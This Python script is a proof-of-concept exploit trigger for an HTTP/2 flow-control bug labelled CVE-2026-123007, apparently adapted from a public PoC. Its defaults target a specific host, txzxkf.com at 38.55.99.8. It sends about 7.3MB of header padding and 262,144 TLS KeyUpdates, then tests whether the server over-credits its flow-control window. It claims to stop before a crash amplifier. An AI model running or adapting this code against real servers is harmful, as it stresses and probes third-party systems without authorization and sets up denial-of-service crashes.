#!/usr/bin/env python3
"""Non-destructive CVE-2026-123007 accounting oracle (adapted for txzxkf.com).

Based on Rapid7's simple-trigger-poc.py (sfewer-r7/CVE-2026-123007), commit
ebff45f1b52e70f135fcdb70e3eb334095680fd3. Differences:
  * target IP / SNI / port / path are CLI arguments;
  * every body-bearing request uses an HTTP Range of exactly 896 bytes so the
    original 896-byte accounting equations hold against any static page;
  * execution STOPS after the cleanup over-credit oracle (PING acknowledged)
    and never enters the 52 GiB signed-window crash amplifier.

It sends ~7.3MB of HPACK padding plus TLS KeyUpdates, then only checks that
the server accepts the second connection WINDOW_UPDATE after cleanup refunded
queued DATA credit above HTTP/2 MAX (and still answers PING).
"""

import argparse
import ctypes
import datetime
import hashlib
import json
import socket
import ssl
import sys
import time

MAX = 0x7fffffff
PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"

DATA = 0
HEADERS = 1
RST_STREAM = 3
SETTINGS = 4
PING = 6
GOAWAY = 7
WINDOW_UPDATE = 8
END_STREAM = 1
ACK = 1
END_HEADERS = 4
FLOW_CONTROL_ERROR = 3
CANCEL = 8
KIND_NAMES = {0: "DATA", 1: "HEADERS", 2: "PRIORITY", 3: "RST_STREAM", 4: "SETTINGS",
              5: "PUSH_PROMISE", 6: "PING", 7: "GOAWAY", 8: "WINDOW_UPDATE", 9: "CONTINUATION"}

AUTHORITY = 1
METHOD = 2
PATH_H = 4
RANGE = 50


def frame(kind, flags, stream, data=b""):
    return len(data).to_bytes(3, "big") + bytes((kind, flags)) + stream.to_bytes(4, "big") + data


def integer(value, bits, mask=0):
    maximum = (1 << bits) - 1
    if value < maximum:
        return bytes((mask | value,))
    data = bytearray((mask | maximum,))
    value -= maximum
    while value >= 128:
        data.append((value & 127) | 128)
        value >>= 7
    return bytes(data) + bytes((value,))


def literal(name, value):
    value = value.encode()
    return integer(name, 4) + integer(len(value), 7) + value


def request(stream, authority, path, extra):
    return frame(
        HEADERS, END_STREAM | END_HEADERS, stream,
        b"\x82\x87" + literal(AUTHORITY, authority) + literal(PATH_H, path) + extra)


def setting(value):
    return frame(SETTINGS, 0, 0, b"\0\4" + value.to_bytes(4, "big"))


def update(stream, value):
    return frame(WINDOW_UPDATE, 0, stream, value.to_bytes(4, "big"))


def reset(stream):
    return frame(RST_STREAM, 0, stream, CANCEL.to_bytes(4, "big"))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--ip", default="38.55.99.8")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--sni", default="txzxkf.com")
    ap.add_argument("--authority", default="txzxkf.com")
    ap.add_argument("--path", default="/index.html")
    ap.add_argument("--body-size", type=int, default=896)
    ap.add_argument("--out", default="")
    ap.add_argument("--mode", choices=("carrier", "direct"), default="carrier")
    ap.add_argument("--pre-event-wait", type=float, default=0.05)
    args = ap.parse_args()

    if (sys.implementation.name != "cpython" or sys.version_info[:2] < (3, 10)
            or ctypes.sizeof(ctypes.c_void_p) != 8
            or ssl.OPENSSL_VERSION_INFO[0] != 3):
        raise RuntimeError("need 64-bit CPython >=3.10 linked to OpenSSL 3")

    host, port, authority, path = args.ip, args.port, args.authority, args.path
    size = args.body_size
    full_range = literal(RANGE, f"bytes=0-{size - 1}")
    ev = {
        "ts": datetime.datetime.now(datetime.timezone.utc).isoformat(),
        "target": f"{host}:{port}",
        "sni": args.sni,
        "path": path,
        "body_size": size,
        "python": sys.version.split()[0],
        "openssl": ssl.OPENSSL_VERSION,
        "poc_basis": "Rapid7 simple-trigger-poc.py ebff45f1b52e70f135fcdb70e3eb334095680fd3 (stop before crash amplifier)",
        "script_sha256": hashlib.sha256(open(__file__, "rb").read()).hexdigest(),
    }

    raw = socket.socket()
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_MAXSEG, 1460)
    raw.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 262144)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_WINDOW_CLAMP, 262144)
    raw.settimeout(3)
    raw.connect((host, port))

    incoming, outgoing = ssl.MemoryBIO(), ssl.MemoryBIO()
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    context.minimum_version = context.maximum_version = ssl.TLSVersion.TLSv1_3
    context.set_alpn_protocols(("h2",))
    tls = context.wrap_bio(incoming, outgoing, server_hostname=args.sni)

    def flush():
        raw.sendall(outgoing.read())

    while True:
        try:
            tls.do_handshake()
            flush()
            break
        except ssl.SSLWantReadError:
            flush()
            ciphertext = raw.recv(262144)
            if not ciphertext:
                raise RuntimeError("connection closed during TLS handshake")
            incoming.write(ciphertext)
    if tls.selected_alpn_protocol() != "h2":
        raise RuntimeError("target did not negotiate HTTP/2")
    ev["alpn"] = tls.selected_alpn_protocol()
    ev["tls_version"] = tls.version()

    def encrypt(data):
        data = memoryview(data)
        while data:
            data = data[tls.write(data):]

    def send(data):
        encrypt(data)
        flush()

    receive_buffer = bytearray()
    received_frames = []

    def remember(data):
        receive_buffer.extend(data)
        while len(receive_buffer) >= 9:
            length = int.from_bytes(receive_buffer[:3], "big")
            if len(receive_buffer) < 9 + length:
                return
            kind, flags = receive_buffer[3], receive_buffer[4]
            stream = int.from_bytes(receive_buffer[5:9], "big") & MAX
            payload = bytes(receive_buffer[9:9 + length])
            del receive_buffer[:9 + length]
            received_frames.append((kind, flags, stream, payload))

    def drain(seconds):
        plaintext = bytearray()
        deadline = time.monotonic() + seconds
        raw.settimeout(.25)
        while time.monotonic() < deadline:
            try:
                data = raw.recv(262144)
                if not data:
                    return bytes(plaintext), False
                incoming.write(data)
                while True:
                    try:
                        cleartext = tls.read(262144)
                        if not cleartext:
                            return bytes(plaintext), False
                        plaintext.extend(cleartext)
                        remember(cleartext)
                    except ssl.SSLWantReadError:
                        break
                flush()
            except socket.timeout:
                pass
        return bytes(plaintext), True

    send(PREFACE + frame(SETTINGS, 0, 0, b"\0\1\0\0\0\0\0\4\0\0\xff\xff"))
    drain(1)

    send(frame(SETTINGS, ACK, 0))
    send(request(1, authority, path, full_range) + request(3, authority, path, full_range))
    drain(1)

    send(b"".join(request(stream, authority, path, full_range) for stream in range(5, 147, 2))
         + request(147, authority, path, literal(RANGE, "bytes=0-126")))
    drain(2)

    raw.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1024)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_WINDOW_CLAMP, 1024)

    send(setting(0))
    time.sleep(.05)
    send(request(149, authority, path, full_range) + request(151, authority, path, full_range))
    time.sleep(.05)
    send(update(149, size) + update(151, size))
    time.sleep(args.pre_event_wait)

    event = (
        update(0, 2 * size)
        + update(0, MAX)
        + update(149, MAX - 1)
        + update(151, MAX - 1)
        + setting(2)
        + update(0, MAX)
        + setting(65535)
        + request(155, authority, path, literal(RANGE, "bytes=0-9"))
    )
    head = (
        literal(METHOD, "HEAD") + b"\x87" + literal(AUTHORITY, authority)
        + literal(PATH_H, path)
    )
    t0 = time.monotonic()
    if args.mode == "carrier":
        carrier = frame(
            HEADERS, END_STREAM | END_HEADERS, 153,
            b"\x20" * (7340032 - len(event) - 9 - len(head)) + head)
        encrypt(carrier + event)
        flight = bytearray(outgoing.read())

        libssl = ctypes.CDLL("libssl.so.3")
        libssl.SSL_key_update.argtypes = (ctypes.c_void_p, ctypes.c_int)
        libssl.SSL_do_handshake.argtypes = (ctypes.c_void_p,)
        handle = ctypes.c_void_p(ctypes.c_void_p.from_address(id(tls._sslobj) + 24).value)
        if not handle.value:
            raise RuntimeError("could not locate OpenSSL handle")
        for _ in range(262144):
            if libssl.SSL_key_update(handle, 1) != 1 or libssl.SSL_do_handshake(handle) != 1:
                raise RuntimeError("TLS KeyUpdate failed")
        flight.extend(outgoing.read())

        raw.settimeout(600)
        raw.sendall(flight)
        ev["mode"] = "carrier"
        ev["sent_bytes"] = len(flight)
        ev["keyupdates"] = 262144
        time.sleep(5)
    else:
        send(event)
        ev["mode"] = "direct"
        ev["sent_bytes"] = len(event)
        ev["keyupdates"] = 0
        time.sleep(0.5)
    ev["send_elapsed"] = round(time.monotonic() - t0, 2)

    raw.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 262144)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_WINDOW_CLAMP, 262144)
    pre_plain, pre_live = drain(30)
    ev["alive_after_event"] = bool(pre_live)
    ev["event_stage_plaintext_len"] = len(pre_plain)

    def describe_frame(kind, flags, stream, payload):
        d = {"kind": KIND_NAMES.get(kind, kind), "flags": flags, "stream": stream, "len": len(payload)}
        if kind == RST_STREAM and len(payload) == 4:
            d["err"] = int.from_bytes(payload, "big")
        if kind == GOAWAY and len(payload) >= 8:
            d["last_stream"] = int.from_bytes(payload[:4], "big") & MAX
            d["err"] = int.from_bytes(payload[4:8], "big")
        return d

    ev["frames_count"] = len(received_frames)
    ev["frames"] = [describe_frame(*f) for f in received_frames]
    counts = {}
    for k, _, _, _ in received_frames:
        counts[KIND_NAMES.get(k, str(k))] = counts.get(KIND_NAMES.get(k, str(k)), 0) + 1
    ev["frame_kind_counts"] = counts

    reset_errors = {
        stream: int.from_bytes(payload, "big")
        for kind, _, stream, payload in received_frames
        if kind == RST_STREAM and stream in (149, 151) and len(payload) == 4
    }
    public_body = b"".join(
        payload for kind, _, stream, payload in received_frames
        if kind == DATA and stream == 1
    )
    release_frames = [
        (flags, payload)
        for kind, flags, stream, payload in received_frames
        if kind == DATA and stream == 155
    ]
    release_body = b"".join(payload for _, payload in release_frames)
    ev["reset_errors"] = {str(k): v for k, v in reset_errors.items()}
    ev["public_body_len"] = len(public_body)
    ev["release_body_len"] = len(release_body)
    ev["release_matches_first10"] = bool(release_body and release_body == public_body[:10])
    ev["release_data_frames"] = len(release_frames)

    ok_resets = reset_errors == {149: FLOW_CONTROL_ERROR, 151: FLOW_CONTROL_ERROR}
    ok_release = (bool(release_frames) and bool(release_frames[-1][0] & END_STREAM)
                  and len(public_body) == size and release_body == public_body[:10])
    if not (ok_resets and ok_release):
        ev["verdict"] = "INCONCLUSIVE_OR_NOT_VULNERABLE"
        ev["detail"] = "server did not reset both over-credited streams / release expected range bytes"
        if args.out:
            json.dump(ev, open(args.out, "w"), ensure_ascii=False, indent=1)
        print(json.dumps(ev, ensure_ascii=False, indent=1))
        return 2

    sync = frame(PING, 0, 0, b"POC-SYNC")
    before_sync = len(received_frames)
    send(sync)
    _, live = drain(5)
    ping_ack = (live and any(
        kind == PING and flags & ACK and stream == 0 and payload == b"POC-SYNC"
        for kind, flags, stream, payload in received_frames[before_sync:]))
    ev["ping_ack_after_overcredit"] = bool(ping_ack)
    if ping_ack:
        ev["verdict"] = "OVER_CREDIT_CONFIRMED"
        ev["detail"] = ("cleanup refunded queued DATA credit above HTTP/2 MAX; "
                        "second connection WINDOW_UPDATE(0,MAX) accepted; PING acknowledged")
        print("cleanup over-credit confirmed; stopping before crash amplifier (non-destructive mode)")
    else:
        ev["verdict"] = "NO_OVER_CREDIT_PING_NOT_ACKED"
    if args.out:
        json.dump(ev, open(args.out, "w"), ensure_ascii=False, indent=1)
    print(json.dumps(ev, ensure_ascii=False, indent=1))
    raw.close()
    return 0 if ping_ack else 1


if __name__ == "__main__":
    sys.exit(main())
